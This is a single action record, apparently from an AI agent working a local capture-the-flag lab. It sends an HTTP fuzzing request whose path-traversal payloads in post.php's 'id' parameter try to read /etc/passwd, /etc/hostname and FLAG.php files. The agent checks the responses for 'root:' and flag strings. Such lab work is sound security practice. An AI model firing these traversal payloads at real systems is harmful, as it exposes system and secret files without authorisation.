# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":8,"packet":"GET /post.php?id={{list(../../../../etc/passwd|../../../../etc/hostname|../../../index.php|../index.php|../../../../var/www/html/index.php|../../../../FLAG.php|../../FLAG.php|../../../FLAG.php)}} HTTP/1.1\r\nHost: 127.0.0.1:32875\r\nUser-Agent: Mozilla/5.0\r\n\r\n","regexp-match":"Post not found|root:|FLAG\\{"},"identifier":"depth4_file_oracle"}
```

